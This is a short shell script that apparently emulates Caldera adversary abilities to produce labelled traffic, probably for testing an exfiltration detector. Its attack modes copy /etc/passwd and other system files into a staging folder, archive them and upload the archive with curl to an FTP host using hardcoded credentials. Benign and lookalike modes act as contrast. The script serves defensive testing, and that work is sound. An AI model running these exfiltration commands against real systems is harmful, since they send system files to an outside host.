set -e
sleep 3
# Caldera variables: paw = agent id (6 lowercase letters), host.dir.staged from "Create staging directory"
paw=xqkzvd; staged=/tmp/staged
mkdir -p $staged; cp /etc/passwd /etc/hosts /etc/os-release $staged/
case "$1" in
 attack)  # "Compress staged directory" (linux sh), then ability d754878c (linux sh) verbatim
   tar -P -zcf $staged.tar.gz $staged && echo $staged.tar.gz
   LocalFile="$staged.tar.gz";
   RemoteName="$(date '+%Y%m%d%H%M%S')-exfil-$paw-$(basename $LocalFile)";
   curl -T $staged.tar.gz ftp://victim/$RemoteName --user ftpuser:'Exf1lPass!' ;;
 attack-gpg)  # password-protected compress ability variant (tar | gpg -c), same exfil ability
   tar -C $staged -czf - . > $staged.tar.gz.gpg
   LocalFile="$staged.tar.gz.gpg";
   RemoteName="$(date '+%Y%m%d%H%M%S')-exfil-$paw-$(basename $LocalFile)";
   curl -T $staged.tar.gz.gpg ftp://victim/$RemoteName --user ftpuser:'Exf1lPass!' ;;
 benign)
   echo 'meeting notes' > /tmp/notes.txt
   curl -s -T /tmp/notes.txt ftp://victim/notes.txt --user ftpuser:'Exf1lPass!'
   curl -s -o /dev/null ftp://victim/public.txt --user ftpuser:'Exf1lPass!'
   curl -s --list-only ftp://victim/ --user ftpuser:'Exf1lPass!' ;;
 lookalike-archive)
   tar -czf /tmp/site-backup.tar.gz -C /etc hostname hosts
   curl -s -T /tmp/site-backup.tar.gz ftp://victim/site-backup.tar.gz --user ftpuser:'Exf1lPass!' ;;
 *) echo "unknown mode $1"; exit 2;;
esac
